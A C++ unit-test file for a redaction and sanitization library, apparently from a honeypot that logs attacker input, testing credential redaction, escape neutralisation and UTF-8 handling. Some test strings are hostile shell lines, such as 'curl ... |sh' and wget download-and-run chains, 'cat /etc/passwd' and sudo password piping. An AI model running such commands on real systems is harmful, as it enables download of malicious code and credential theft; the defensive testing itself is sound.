#include <arapuca/util/redaction.hpp>

#include <nlohmann/json.hpp>

#include <gtest/gtest.h>

#include <chrono>
#include <cstddef>
#include <string>

namespace {

using arapuca::util::redact_fields;
using arapuca::util::redact_url;
using arapuca::util::redact_urls_in_text;
using arapuca::util::sanitize;
using arapuca::util::sensitive_key;

TEST(Redaction, CommonCredentialNamesAreSensitive) {
    for (const char* name : {"pass",
                             "pwd",
                             "pw",
                             "psw",
                             "sid",
                             "sig",
                             "code",
                             "X-Amz-Signature",
                             "X-Amz-Credential",
                             "jwt",
                             "PHPSESSID",
                             "session_id",
                             "user_pass"}) {
        EXPECT_TRUE(sensitive_key(name)) << name;
    }
    for (const char* name : {"user", "side", "design", "page", "q", "lang"}) {
        EXPECT_FALSE(sensitive_key(name)) << name;
    }
}

TEST(Redaction, QueryFragmentAndNestedUrlsAreRedacted) {
    EXPECT_EQ("user=admin&pass=[redacted]", redact_fields("user=admin&pass=x"));
    EXPECT_EQ("http://h/cb#access_token=[redacted]&state=1",
              redact_url("http://h/cb#access_token=abc&state=1"));
    EXPECT_EQ("http://h/?r=http://inner/&pwd=[redacted]",
              redact_url("http://h/?r=http://u:p@inner/&pwd=1"));
}

// A URL percent-encoded into a parameter, as a redirect_uri carries it,
// hides its token from a check that looks for "://".
TEST(Redaction, APercentEncodedNestedUrlIsRedacted) {
    EXPECT_EQ("http://h/?redirect_uri=https%3A%2F%2Fapp%2Fcb%3Ftoken%3D%5Bredacted%5D&x=1",
              redact_url("http://h/?redirect_uri=https%3A%2F%2Fapp%2Fcb%3Ftoken%3Dabc&x=1"));
    // Lower case hex, and userinfo in the inner URL.
    EXPECT_EQ("http://h/?r=http%3A%2F%2Finner%2F",
              redact_url("http://h/?r=http%3a%2f%2fu%3ap%40inner%2f"));
    // Nothing to hide: the value is recorded as it came, case and all.
    EXPECT_EQ("http://h/?r=https%3a%2f%2fapp%2fcb%3fstate%3d1",
              redact_url("http://h/?r=https%3a%2f%2fapp%2fcb%3fstate%3d1"));
    // Encoded twice: each level is decoded once more, within the depth bound.
    EXPECT_EQ("a=http%3A%2F%2Fh%2F%3Fb%3Dhttp%253A%252F%252Fi%252F%253Fkey%253D%255Bredacted%255D",
              redact_fields("a=http%3A%2F%2Fh%2F%3Fb%3Dhttp%253A%252F%252Fi%252F%253Fkey%253Ds"));
    // A % that is not an escape stays as it is.
    EXPECT_EQ("q=100%25%3A%2F%2F%zz", redact_fields("q=100%25%3A%2F%2F%zz"));
}

TEST(Redaction, EveryUrlInACommandLineIsRedacted) {
    EXPECT_EQ("cd${IFS}/tmp;wget${IFS}http://h/a;wget${IFS}http://h2/b",
              redact_urls_in_text("cd${IFS}/tmp;wget${IFS}http://h/a;wget${IFS}http://u:p@h2/b"));
    EXPECT_EQ("x?y wget http://h/?a=1&token=[redacted]",
              redact_urls_in_text("x?y wget http://root:pw@h/?a=1&token=s"));
    EXPECT_EQ("curl -o x http://203.0.113.9|sh",
              redact_urls_in_text("curl -o x http://root:S3cret@203.0.113.9|sh"));
}

// A shell metacharacter ends the URL, not the query string after it.
TEST(Redaction, QueryAfterAShellMetacharacterIsStillRedacted) {
    EXPECT_EQ("curl \"http://h/x?a=$X&token=[redacted]\"",
              redact_urls_in_text("curl \"http://h/x?a=$X&token=abc\""));
    EXPECT_EQ("wget 'http://h/?a=1;token=[redacted]'",
              redact_urls_in_text("wget 'http://h/?a=1;token=s'"));
    EXPECT_EQ("curl http://h/?a=1\\&token=[redacted] -o x",
              redact_urls_in_text("curl http://h/?a=1\\&token=s -o x"));
    EXPECT_EQ("cd /tmp;wget http://h/a;sh a", redact_urls_in_text("cd /tmp;wget http://h/a;sh a"));
}

TEST(Redaction, SecretsWithoutASchemeAreRedacted) {
    EXPECT_TRUE(sensitive_key("private_key"));
    EXPECT_TRUE(sensitive_key("otp"));
    EXPECT_TRUE(sensitive_key("bearer"));
    EXPECT_EQ("curl -H 'Authorization: Bearer [redacted]' https://h/",
              redact_urls_in_text("curl -H 'Authorization: Bearer abc123' https://h/"));
    EXPECT_EQ("curl user:[redacted]@h/path", redact_urls_in_text("curl user:pw@h/path"));
    EXPECT_EQ("token=[redacted] page=2", redact_urls_in_text("token=abc page=2"));
    EXPECT_EQ("echo [redacted] | sudo -S id", redact_urls_in_text("echo hunter2 | sudo -S id"));
    EXPECT_EQ("sudo -S id <<<[redacted]", redact_urls_in_text("sudo -S id <<<hunter2"));
    // Double-encoded nested URL in a field.
    EXPECT_EQ("a=http%253A%252F%252Fh%252F%253Ftoken%253D%255Bredacted%255D",
              redact_fields("a=http%253A%252F%252Fh%252F%253Ftoken%253Dabc"));
    // Ordinary assignments and words survive.
    EXPECT_EQ("page=2 side=left echo hello | sudo id",
              redact_urls_in_text("page=2 side=left echo hello | sudo id"));
}

// Every match on a long line is redacted, and the cost stays linear: an
// exec stdin of 64 KiB packed with assignments, credentials and userinfo
// once took one full copy and rescan per match.
TEST(Redaction, ManyBareSecretsAreRedactedInLinearTime) {
    std::string line;
    std::string expected;
    while (line.size() < std::size_t{64} * 1024) {
        line += "pw=1 Bearer t u:p@h ";
        expected += "pw=[redacted] Bearer [redacted] u:[redacted]@h ";
    }
    const auto started = std::chrono::steady_clock::now();
    const std::string redacted = redact_urls_in_text(line);
    const auto elapsed = std::chrono::steady_clock::now() - started;
    EXPECT_EQ(expected, redacted);
    EXPECT_LT(elapsed, std::chrono::seconds(1));
}

TEST(Redaction, PlainAsciiPassesThrough) {
    const auto result = sanitize("cat /etc/passwd", 100);
    EXPECT_EQ("cat /etc/passwd", result.text);
    EXPECT_FALSE(result.truncated);
}

TEST(Redaction, ValidUtf8IsPreserved) {
    // "ação" in UTF-8, the kind of thing a real user types and a mangled
    // encoding would destroy.
    const std::string input = "a\xC3\xA7\xC3\xA3o";
    const auto result = sanitize(input, 100);
    EXPECT_EQ(input, result.text);
}

TEST(Redaction, ControlCharactersBecomeVisibleEscapes) {
    const auto result = sanitize(std::string("a\nb\tc\x1b[2J", 9), 100);
    EXPECT_EQ("a\\x0ab\\x09c\\x1b[2J", result.text);
    EXPECT_EQ(std::string::npos, result.text.find('\n'));
}

// A terminal escape in a log file can forge output in the operator's terminal
// when the file is read with cat. Neutralizing it is the whole point.
TEST(Redaction, NoRawEscapeSurvives) {
    const auto result = sanitize(std::string("\x1b]0;pwned\x07", 10), 100);
    EXPECT_EQ(std::string::npos, result.text.find('\x1b'));
    EXPECT_EQ(std::string::npos, result.text.find('\x07'));
}

TEST(Redaction, InvalidUtf8BecomesEscapes) {
    const auto result = sanitize(std::string("\xFF\xFE", 2), 100);
    EXPECT_EQ("\\xff\\xfe", result.text);
}

TEST(Redaction, TruncatedUtf8SequenceIsEscaped) {
    // A lead byte announcing three bytes but only two present.
    const auto result = sanitize(std::string("\xE2\x82", 2), 100);
    EXPECT_EQ("\\xe2\\x82", result.text);
}

TEST(Redaction, OverlongEncodingIsRejected) {
    // 0xC0 0xAF is an overlong encoding of '/', the classic path traversal
    // smuggling trick. It must not decode to a slash.
    const auto result = sanitize(std::string("\xC0\xAF", 2), 100);
    EXPECT_EQ("\\xc0\\xaf", result.text);
    EXPECT_EQ(std::string::npos, result.text.find('/'));
}

TEST(Redaction, SurrogateHalfIsRejected) {
    const auto result = sanitize(std::string("\xED\xA0\x80", 3), 100);
    EXPECT_EQ("\\xed\\xa0\\x80", result.text);
}

TEST(Redaction, TruncationIsFlaggedAndNeverSplitsASequence) {
    const std::string input = "aaa\xC3\xA7";  // three ASCII then a two byte sequence
    const auto result = sanitize(input, 4);
    EXPECT_EQ("aaa", result.text);
    EXPECT_TRUE(result.truncated);
}

TEST(Redaction, TruncationNeverSplitsAnEscape) {
    const auto result = sanitize(std::string("ab\x01", 3), 5);
    // Two ASCII bytes leave three of the budget, and an escape needs four.
    EXPECT_EQ("ab", result.text);
    EXPECT_TRUE(result.truncated);
}

TEST(Redaction, EmptyInput) {
    const auto result = sanitize("", 100);
    EXPECT_TRUE(result.text.empty());
    EXPECT_FALSE(result.truncated);
}

TEST(Redaction, ZeroBudget) {
    const auto result = sanitize("abc", 0);
    EXPECT_TRUE(result.text.empty());
    EXPECT_TRUE(result.truncated);
}

// The reason this module exists: nlohmann::json throws on invalid UTF-8, and
// a throw on a session thread would be a remote denial of service.
TEST(Redaction, OutputIsAlwaysJsonSerializable) {
    for (int byte = 0; byte < 256; ++byte) {
        const std::string input(3, static_cast<char>(byte));
        const auto result = sanitize(input, 64);
        const nlohmann::json value = result.text;
        EXPECT_NO_THROW({ (void)value.dump(); }) << "byte " << byte;
    }
}

TEST(Redaction, EveryTwoByteCombinationIsSerializable) {
    for (int first = 0xC0; first < 0x100; ++first) {
        for (int second = 0; second < 256; ++second) {
            std::string input;
            input.push_back(static_cast<char>(first));
            input.push_back(static_cast<char>(second));
            const auto result = sanitize(input, 64);
            const nlohmann::json value = result.text;
            EXPECT_NO_THROW({ (void)value.dump(); }) << first << " " << second;
        }
    }
}

// Valid UTF-8 can still be a control: C1 codes, and the bidirectional marks
// that make a terminal or a dashboard show a command in a different order
// from the one the attacker sent.
TEST(Sanitize, C1AndBidiControlsAreEscaped) {
    EXPECT_EQ("a\\xc2\\x9bb",
              sanitize("a\xC2\x9B"
                       "b",
                       100)
                  .text);
    // The override and isolate characters are built from their bytes, so
    // that no literal in this file holds one.
    EXPECT_EQ("x\\xe2\\x80\\xaey", sanitize(std::string("x\xE2\x80") + "\xAEy", 100).text);
    EXPECT_EQ("\\xe2\\x81\\xa6", sanitize(std::string("\xE2\x81") + "\xA6", 100).text);
    EXPECT_EQ("\\xd8\\x9c", sanitize("\xD8\x9C", 100).text);
    // Ordinary text in the same ranges stays as it was.
    EXPECT_EQ("caf\xC3\xA9 \xC2\xA0 \xE2\x80\x94",
              sanitize("caf\xC3\xA9 \xC2\xA0 \xE2\x80\x94", 100).text);
}

TEST(Sanitize, AnEscapedSequenceIsNeverCutInHalf) {
    const auto result = sanitize(std::string("ab\xE2\x80") + "\xAE", 10);
    EXPECT_TRUE(result.truncated);
    EXPECT_EQ("ab", result.text);
}

}  // namespace
